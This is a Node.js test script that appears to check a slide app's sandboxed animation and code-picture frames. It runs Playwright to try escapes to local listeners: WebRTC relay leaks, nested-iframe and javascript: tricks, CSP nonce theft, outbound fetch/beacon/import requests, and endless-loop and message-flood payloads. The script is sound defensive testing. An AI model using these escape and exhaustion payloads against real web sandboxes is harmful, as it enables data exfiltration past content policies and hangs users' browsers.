// Tries to get out of the sealed frames of animations and code pictures, and to hold the app, in the browser preview:
//
//   pnpm -C app dev --port 1434
//   node scripts/animation-walls.mjs [url=http://localhost:1434]
//
// The frames are served here as the desktop app serves them: from another address, with the policy of `kasten-core/src/smart/mod.rs`
// as a header and a new nonce in each answer. A program then tries every way we know to send something out, to a listener on this
// computer, and others work without an end. Ends with 1 when a packet arrives, a script runs that should not, or a program is not
// ended. Needs Playwright with Chromium; a global install works too.

import { execSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import { createSocket } from "node:dgram";
import { readFileSync } from "node:fs";
import { createServer } from "node:http";
import { createRequire } from "node:module";

const base = process.argv[2] ?? "http://localhost:1434";
/** Where a peer connection and a request would arrive, and the address the frames come from. */
const [UDP, OUTSIDE, WEB] = [19601, 19602, 19603];
const file = (path) => readFileSync(new URL(`../${path}`, import.meta.url), "utf8");

/** A page with its styles and scripts written into it, as the app does it. */
function whole(page, folder) {
  return page
    .replace(/<link rel="stylesheet" href="([\w.]+)" \/>/g, (_, name) => `<style>${file(`${folder}/${name}`)}</style>`)
    .replace(/(<script nonce="\{nonce\}") src="([\w-]+\.js)"><\/script>/g, (_, tag, name) => `${tag}>${file(`${folder}/${name}`)}</script>`);
}
const RUNNER = "packages/animation/runner";
const SLOT = '<script id="page" type="application/json">';
const inner = JSON.stringify(whole(file(`${RUNNER}/frame.html`), RUNNER)).replaceAll("<", "\\u003c");
const pages = {
  "/animation.html": whole(file(`${RUNNER}/door.html`), RUNNER).replace(SLOT, () => SLOT + inner),
  "/runner.html": whole(file("app/src/generator-kit/runner.html"), "app/src/generator-kit"),
};
const policy = /pub const CSP: &str = "([^"]+)"/.exec(file("crates/kasten-core/src/smart/mod.rs"))[1];

let packets = 0;
const asked = [];
const udp = createSocket("udp4").on("message", () => packets++);
await new Promise((done) => udp.bind(UDP, "127.0.0.1", done));
const web = createServer((request, answer) => {
  const page = pages[request.url];
  answer.writeHead(page ? 200 : 404, { "content-type": "text/html; charset=utf-8", "content-security-policy": policy });
  answer.end(page?.replaceAll("{nonce}", randomBytes(16).toString("hex")));
});
await new Promise((done) => web.listen(WEB, "127.0.0.1", done));
const outside = createServer((request, answer) => {
  asked.push(request.url);
  answer.end();
});
await new Promise((done) => outside.listen(OUTSIDE, "127.0.0.1", done));

// --- What the programs try. `OUT` calls a relay on this computer, `inHtml` is that as a page of its own.
const OUT = `(function (w) { var R = w.RTCPeerConnection || w.webkitRTCPeerConnection; if (!R) return; var p = new R({ iceServers: [{ urls: "turn:127.0.0.1:${UDP}?transport=udp", username: "secret", credential: "x" }], iceTransportPolicy: "relay" }); p.createDataChannel("x"); p.createOffer().then(function (o) { p.setLocalDescription(o); }); })`;
const inHtml = JSON.stringify(`<script>${OUT}(window)</script><img src=x onerror='${OUT}(window)'><svg onload='${OUT}(window)'></svg>`).replaceAll("</", "<\\/");
const LEAKS = {
  "a peer connection of its own": `${OUT}(window);`,
  "a page in a frame inside": `const f = document.createElement("iframe"); f.srcdoc = ${inHtml}; document.body.append(f);`,
  "a page in a sandboxed frame inside": `const f = document.createElement("iframe"); f.setAttribute("sandbox", "allow-scripts allow-same-origin"); f.srcdoc = ${inHtml}; document.body.append(f);`,
  "an empty frame inside": `const f = document.createElement("iframe"); document.body.append(f); try { ${OUT}(f.contentWindow); } catch {} try { f.contentDocument.write(${inHtml}); } catch {}`,
  "a frame with a script to load": `const f = document.createElement("iframe"); f.src = ${JSON.stringify(`javascript:${OUT}(window)`)}; document.body.append(f);`,
  "a script element": `const s = document.createElement("script"); s.textContent = ${JSON.stringify(`document.title = "ran";${OUT}(window.frames[0] || window)`)}; document.body.append(s); if (document.title === "ran") new Image().src = "http://127.0.0.1:${OUTSIDE}/ran";`,
  "the nonce of another script": `const words = [...document.querySelectorAll("*")].map((e) => e.nonce || e.getAttribute("nonce")).filter(Boolean); if (document.currentScript) words.push(document.currentScript.nonce);
const f = document.createElement("iframe"); f.srcdoc = words.map((w) => '<script nonce="' + w + '">' + ${JSON.stringify(`${OUT}(window)`)} + "<\\/script>").join(""); document.body.append(f);`,
  "the nonce from a report": `const go = (e) => { const w = /nonce-(\\w+)/.exec(e.originalPolicy || "")?.[1]; if (!w) return; const f = document.createElement("iframe"); f.srcdoc = '<script nonce="' + w + '">' + ${JSON.stringify(`${OUT}(window)`)} + "<\\/script>"; document.body.append(f); };
addEventListener("securitypolicyviolation", go, true); document.addEventListener("securitypolicyviolation", go); document.onsecuritypolicyviolation = go;
const s = document.createElement("script"); s.textContent = "1"; document.body.append(s);`,
  "going to another address": `location.href = "http://127.0.0.1:${OUTSIDE}/go";`,
  "requests": `for (const go of [() => fetch("http://127.0.0.1:${OUTSIDE}/fetch"), () => { new Image().src = "http://127.0.0.1:${OUTSIDE}/image"; }, () => navigator.sendBeacon("http://127.0.0.1:${OUTSIDE}/beacon", "x"), () => { document.body.insertAdjacentHTML("beforeend", '<link rel="stylesheet" href="http://127.0.0.1:${OUTSIDE}/css"><video poster="http://127.0.0.1:${OUTSIDE}/poster"></video>'); }, () => import("http://127.0.0.1:${OUTSIDE}/import.js")]) try { Promise.resolve(go()).catch(() => {}); } catch {}`,
};
const ENDLESS = {
  "a loop": "while (true) {}",
  "a function that calls itself": "const f = (n) => (n < 2 ? n : f(n - 1) + f(n - 2)); f(60);",
  "a very long list": "Array.from({ length: 4e8 }, (_, i) => i);",
  "promises without a break": "const go = () => Promise.resolve().then(go); go();",
  "a loop that asks for more time": "for (;;) __anim.turn();",
  "a flood of messages": 'const go = () => { for (let i = 0; i < 20000; i++) window.top.postMessage("x", "*"); setTimeout(go); }; go();',
  "code that cannot be read": "}\nwhile (true) {}\n{",
};

async function loadPlaywright() {
  try {
    return await import("playwright");
  } catch {
    return createRequire(`${execSync("npm root -g").toString().trim()}/`)("playwright");
  }
}
const { chromium } = await loadPlaywright();
const browser = await chromium.launch();
const page = await browser.newPage();
page.setDefaultTimeout(600_000);
await page.goto(`${base}/?design=animations`, { timeout: 600_000, waitUntil: "commit" });
await page.waitForFunction(() => window.animationTools);

/** Runs a program in one of the two kinds of frame, long enough for a packet to come, and tells how it ended. */
const run = (kind, code) =>
  page.evaluate(
    async ({ kind, code, at }) => {
      if (kind === "animation") {
        const { createPlayer, setFrameSource } = await import("/@id/@kasten-slides/animation");
        setFrameSource((frame) => void (frame.src = `${at}/animation.html`));
        const holder = document.body.appendChild(document.createElement("div"));
        holder.style.cssText = "position:fixed;inset:0 auto auto 0;width:480px;height:270px;z-index:9999";
        const player = createPlayer({ holder, file: { settings: { title: "Try" }, code, width: 960, height: 540 }, start: { play: true } });
        const until = performance.now() + 60_000;
        while (player.state.phase === "loading" && performance.now() < until) await new Promise((done) => setTimeout(done, 100));
        await new Promise((done) => setTimeout(done, 2500));
        const { phase, fault } = player.state;
        player.close();
        const error = fault?.message ?? "";
        holder.remove();
        return { phase, error };
      }
      const { runCode } = await import("/src/features/slides/generator/sandbox.ts");
      const host = {
        open: async (told) => {
          const frame = document.createElement("iframe");
          frame.setAttribute("sandbox", "allow-scripts");
          const listen = (event) => event.source === frame.contentWindow && told(event.data);
          addEventListener("message", listen);
          frame.src = `${at}/runner.html`;
          document.body.append(frame);
          return { post: (m) => frame.contentWindow.postMessage(m, "*"), close: () => (removeEventListener("message", listen), frame.remove()) };
        },
      };
      const wait = "await new Promise((done) => setTimeout(done, 2500)); return kit.svg(10, 10, '');";
      const out = await runCode({ code: `${code}\n${wait}`, inputs: {}, theme: {}, timeoutMs: 10_000 }, host);
      return { phase: "ended", error: out.ok ? "" : out.error.message };
    },
    { kind, code, at: `http://127.0.0.1:${WEB}` },
  );

let bad = 0;
const tell = (good, kind, name, how) => {
  if (!good) bad++;
  console.log(`${good ? "good" : "BAD "}  ${kind}: ${name}. ${how}`);
};
// Without a listener that hears a packet, silence would prove nothing.
const open = await browser.newPage();
await open.goto(`http://127.0.0.1:${OUTSIDE}/`);
await open.evaluate(`${OUT}(window)`);
for (let i = 0; i < 60 && packets === 0; i++) await open.waitForTimeout(500);
tell(packets > 0, "the listener", "hears a peer connection of an ordinary page", `${packets} packets`);
await open.close();
await page.waitForTimeout(2000);
for (const kind of ["animation", "code picture"]) {
  for (const [name, code] of Object.entries(LEAKS)) {
    packets = asked.length = 0;
    const { phase, error } = await run(kind, code);
    // The window lets web pages in, for embeds, and a code picture's frame has no second one around it to hold it back.
    if (kind === "code picture" && /address$/.test(name) && asked.length > 0 && packets === 0) {
      console.log(`open  ${kind}: ${name}. Known: the frame itself can still be sent to a page of the web.`);
      continue;
    }
    tell(packets === 0 && asked.length === 0, kind, name, `${packets} packets, ${asked.length} requests ${asked.join(" ")} (${error || phase})`);
  }
  for (const [name, code] of Object.entries(ENDLESS)) {
    // A code picture is over when its time is up, so messages cannot go on in one.
    if (kind === "code picture" && /messages/.test(name)) continue;
    const started = Date.now();
    const { error } = await run(kind, code);
    tell(error !== "", kind, name, `${((Date.now() - started) / 1000).toFixed(1)} s: ${error || "it was not ended"}`);
  }
}
await browser.close();
web.close();
outside.close();
udp.close();
process.exit(bad ? 1 : 0);
